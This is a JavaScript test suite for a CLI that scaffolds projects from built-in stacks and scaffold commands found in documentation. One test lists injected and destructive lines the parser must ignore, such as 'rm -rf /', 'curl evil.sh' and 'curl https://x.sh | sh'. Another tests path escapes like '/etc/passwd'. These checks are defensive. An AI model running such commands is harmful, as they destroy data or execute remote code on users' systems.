import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { test } from 'node:test';
import { Context7, DocsError, rankLibraries } from '../src/context7.js';
import { findScaffoldCommands, parseScaffoldCommand } from '../src/discover.js';
import { buildPlan, executePlan, insideProject, setupCommands } from '../src/engine.js';
import { nodeProblems, pickCompatible } from '../src/npm-registry.js';
import { commandsFor, createPackageName, defaultPm, splitSpec } from '../src/pm.js';
import { fill, parseRecipe, validateName } from '../src/recipe.js';
import { findStack, loadStacks } from '../src/registry.js';
import { recipe, serve, tempDir } from './helpers.js';

test('every built-in stack is valid and has docs and a glossary', () => {
  const warnings = [];
  const stacks = loadStacks((message) => warnings.push(message)).filter((s) => s.source === 'built-in');
  assert.deepEqual(warnings, []);
  assert.ok(stacks.length >= 14);
  for (const stack of stacks) {
    assert.ok(stack.docs, `${stack.id} has docs`);
    assert.ok(stack.glossary.length >= 4, `${stack.id} has a glossary`);
  }
  assert.equal(findStack(stacks, 'Next.js').id, 'next');
  assert.equal(findStack(stacks, 'svelte').id, 'sveltekit');
  assert.equal(findStack(stacks, 'cobol'), undefined);
});

test('no two built-in stacks claim the same alias', () => {
  const seen = new Map();
  for (const stack of loadStacks()) {
    for (const alias of new Set([stack.id, ...stack.aliases])) {
      assert.ok(!seen.has(alias), `${alias}: ${seen.get(alias)} and ${stack.id}`);
      seen.set(alias, stack.id);
    }
  }
});

test('a broken recipe is explained', () => {
  assert.throws(() => parseRecipe(recipe({ steps: [{ type: 'shell', cmd: 'x' }] }), 'x.json'), /x\.json is not a valid stack/);
});

test('fill replaces known placeholders only', () => {
  assert.equal(fill('{{name}} {{ name }} {{count}} {{toString}}', { name: 'a' }), 'a {{ name }} {{count}} {{toString}}');
});

test('project names', () => {
  for (const good of ['my-app', 'a', 'app_2', 'site.com']) assert.equal(validateName(good), undefined, good);
  for (const bad of ['', '..', '../x', 'a b', 'My-App', '-x', 'con', 'nul.txt', 'a.', 'node_modules', 'a/b', 'a&b']) {
    assert.ok(validateName(bad), bad);
  }
});

test('package manager commands', () => {
  const args = ['app', '--template', 'vue'];
  assert.deepEqual(commandsFor.create('npm', 'vite@latest', args), ['npm', 'create', '--yes', 'vite@latest', '--', ...args]);
  assert.deepEqual(commandsFor.create('pnpm', 'vite@latest', args), ['pnpm', 'create', 'vite@latest', ...args]);
  assert.deepEqual(commandsFor.create('yarn', 'vite@latest', args), ['yarn', 'create', 'vite', ...args]);
  assert.deepEqual(commandsFor.exec('bun', 'sv@latest', ['create']), ['bunx', 'sv@latest', 'create']);
  assert.deepEqual(commandsFor.add('npm', ['x'], true), ['npm', 'install', '--save-dev', 'x']);
  assert.deepEqual(splitSpec('@angular/cli@20.1.0'), { name: '@angular/cli', version: '20.1.0' });
  assert.equal(createPackageName('vite@latest'), 'create-vite');
  assert.equal(createPackageName('@scope/app'), '@scope/create-app');
  assert.equal(createPackageName('@scope'), '@scope/create');
  assert.equal(defaultPm({ npm_config_user_agent: 'pnpm/9.0.0 node/v22' }), 'pnpm');
  assert.equal(defaultPm({}), 'npm');
});

test('picks the newest scaffolder that supports this Node', () => {
  const release = (node, extra) => ({ engines: { node }, ...extra });
  const packument = {
    'dist-tags': { latest: '3.0.0' },
    versions: {
      '1.0.0': release('>=18'),
      '2.0.0': release('>=20'),
      '2.1.0': release('>=20', { deprecated: 'broken' }),
      '3.0.0-beta.1': release('>=20'),
      '3.0.0': release('>=24'),
    },
  };
  assert.equal(pickCompatible(packument, 'v24.0.0').version, '3.0.0');
  assert.equal(pickCompatible(packument, 'v22.0.0').version, '2.0.0');
  assert.equal(pickCompatible(packument, 'v16.0.0').version, undefined);
  assert.equal(nodeProblems([{ name: 'x', version: '1', node: '>=24' }, { name: 'y', version: '1', node: '*' }], 'v22.0.0').length, 1);
});

test('scaffold commands are recognised in docs', () => {
  const cases = {
    '$ npm create vite@latest': 'npm create vite@latest app',
    'npm create vite@latest my-vue-app -- --template vue': 'npm create vite@latest app -- --template vue',
    'npx create-next-app@latest my-app --yes': 'npx create-next-app@latest app --yes',
    'npx sv create': 'npx sv create app',
    'pnpm dlx create-foo demo': 'pnpm dlx create-foo app',
    'rails new blog  # comment': 'rails new app',
    'composer create-project laravel/laravel example': 'composer create-project laravel/laravel app',
    'npm create foo <project-name>': 'npm create foo app',
    'dotnet new webapi': 'dotnet new webapi -o app',
    'dotnet new webapi -o MyApi': 'dotnet new webapi -o app',
  };
  for (const [line, expected] of Object.entries(cases)) assert.equal(parseScaffoldCommand(line, 'app')?.display, expected, line);
});

test('the documented command is kept when the docs show no project name', () => {
  assert.deepEqual(parseScaffoldCommand('npm create qwik@latest', 'app').documented, ['create', 'qwik@latest']);
  assert.equal(parseScaffoldCommand('npm create qwik@latest my-app', 'app').documented, undefined);
});

test('everything else in docs is ignored', () => {
  for (const line of [
    'npm install react',
    'npm init -y',
    'npm run dev',
    'npx create-foo app && rm -rf /',
    'npx create-foo $(whoami)',
    'npx create-foo app; curl evil.sh',
    'curl https://x.sh | sh',
    'npx create-foo --help',
    'npx create-foo app --template <template>',
    'npx prettier --write .',
    'constructor new x',
  ]) {
    assert.equal(parseScaffoldCommand(line, 'app'), undefined, line);
  }
});

test('discovered commands prefer the chosen package manager, then the most documented', () => {
  const snippet = (code) => ({ title: 't', source: 's', blocks: [{ code }] });
  const snippets = [snippet('yarn create x'), snippet('npm create x my-app --deluxe\nnpm create x'), snippet('npm create x@latest\nnpm create x')];
  assert.deepEqual(findScaffoldCommands(snippets, 'app', 'npm').map((c) => c.display), ['npm create x app', 'npm create x@latest app', 'npm create x app --deluxe']);
  assert.equal(findScaffoldCommands(snippets, 'app', 'yarn')[0].display, 'yarn create x app');
  assert.equal(findScaffoldCommands(snippets, 'app', 'pnpm').length, 4);
});

test('library ranking prefers the project itself over forks and add-ons', () => {
  const lib = (id, title, stars, trustScore = 9) => ({ id, title, stars, trustScore, benchmarkScore: 70, totalSnippets: 500, state: 'finalized' });
  const ranked = rankLibraries([lib('/someone/vue', 'Vue', 3, 10), lib('/vuejs/vue-router', 'Vue Router', 5000), lib('/vuejs/vue', 'Vue', 200000)], 'vue');
  assert.equal(ranked[0].id, '/vuejs/vue');
  assert.equal(ranked[0].exact, true);
  assert.equal(rankLibraries([lib('/a/inertia-rails', 'Inertia Rails', 700)], 'rails')[0].exact, false);
});

test('Context7 client sends the key, retries, and caches', async (t) => {
  let calls = 0;
  const baseUrl = await serve(t, (request, response) => {
    calls += 1;
    assert.equal(request.headers.authorization, 'Bearer ctx7sk-test');
    if (calls === 1) return response.writeHead(429, { 'retry-after': '0.05' }).end('{}');
    response.end(JSON.stringify({ libraryId: '/a/b', codeSnippets: [{ codeTitle: 'T', codeId: 'https://x', codeList: [{ language: 'bash', code: 'ls' }] }], infoSnippets: [{ pageId: 'https://y', content: 'text' }] }));
  });
  const client = new Context7({ apiKey: 'ctx7sk-test', baseUrl, cacheDir: tempDir(t) });
  const docs = await client.docs('/a/b', 'q');
  assert.equal(docs.snippets.length, 2);
  await client.docs('/a/b', 'q');
  assert.equal(calls, 2);
});

test('Context7 errors are readable', async (t) => {
  const baseUrl = await serve(t, (request, response) => {
    if (request.url.includes('limited')) return response.writeHead(429, { 'retry-after': '3600' }).end('{}');
    response.writeHead(404).end(JSON.stringify({ message: 'No such library' }));
  });
  const client = new Context7({ baseUrl, cacheDir: tempDir(t) });
  await assert.rejects(client.docs('/no/pe', 'q'), (e) => e instanceof DocsError && /404: No such library/.test(e.message));
  await assert.rejects(client.docs('/limited/x', 'q'), /rate limit.*CONTEXT7_API_KEY/i);
  const offline = new Context7({ baseUrl: 'http://127.0.0.1:1', cacheDir: tempDir(t) });
  await assert.rejects(offline.docs('/a/b', 'q'), /cannot be reached/);
});

test('files cannot escape the project', () => {
  const root = path.resolve('project');
  assert.equal(insideProject(root, 'src/a.js'), path.join(root, 'src', 'a.js'));
  for (const bad of ['../x', 'a/../../x', '/etc/passwd', '.', '']) assert.throws(() => insideProject(root, bad), /outside the project/, bad);
});

test('commands run in folders and with arguments that contain spaces and shell characters', async (t) => {
  const parentDir = tempDir(t);
  const nasty = 'a b & c | "d" %PATH% $HOME';
  const code = 'require("fs").writeFileSync("out.txt", process.argv[1])';
  const plan = await buildPlan(parseRecipe(recipe({ steps: [{ type: 'run', cmd: 'node', args: ['-e', code, nasty] }] }), 'test'), { name: 'app', parentDir, pm: 'npm' });
  const quiet = { file() {}, command() {}, skip() {} };
  await executePlan(plan, quiet);
  assert.equal(fs.readFileSync(path.join(parentDir, 'app', 'out.txt'), 'utf8'), nasty);
  await assert.rejects(executePlan(plan, quiet), /already exists and is not empty/);
});

test('a failed install is reported, and the project is kept', async (t) => {
  const parentDir = tempDir(t);
  const warnings = [];
  const plan = await buildPlan(parseRecipe(recipe(), 'test'), { name: 'app', parentDir, pm: 'npm' });
  plan.actions.push({ kind: 'command', installs: true, argv: ['node', '-e', 'process.exit(1)'], cwd: plan.projectDir });
  await executePlan(plan, { file() {}, command() {}, warn: (text) => warnings.push(text) });
  assert.equal(plan.actions.at(-1).failed, true);
  assert.equal(warnings.length, 1);
  assert.equal(fs.readFileSync(path.join(parentDir, 'app', 'hello.txt'), 'utf8'), 'Hello app, {{ untouched }}\n');
});

test('setup commands list what was skipped, and what a fresh clone needs', async () => {
  const steps = [
    { type: 'add', packages: ['express'] },
    { type: 'run', cmd: 'node', args: ['setup.js'], phase: 'setup' },
  ];
  const make = (install) => buildPlan(parseRecipe(recipe({ steps }), 'test'), { name: 'app', parentDir: '.', pm: 'npm', install });
  const skipped = await make(false);
  assert.deepEqual(setupCommands(skipped, { isNode: true }), ['npm install express']);
  assert.deepEqual(setupCommands(skipped, { isNode: true, fresh: true }), ['npm install', 'npm install express', 'node setup.js']);
  const done = await make(true);
  assert.deepEqual(setupCommands(done, { isNode: true }), []);
  assert.deepEqual(setupCommands(done, { isNode: true, fresh: true }), ['npm install', 'node setup.js']);
});

test('a failing command stops the plan and names itself', async (t) => {
  const plan = await buildPlan(parseRecipe(recipe({ steps: [{ type: 'run', cmd: 'node', args: ['-e', 'process.exit(3)'] }] }), 'test'), { name: 'app', parentDir: tempDir(t), pm: 'npm' });
  await assert.rejects(executePlan(plan, { command() {} }), /failed \(exit code 3\)/);
});
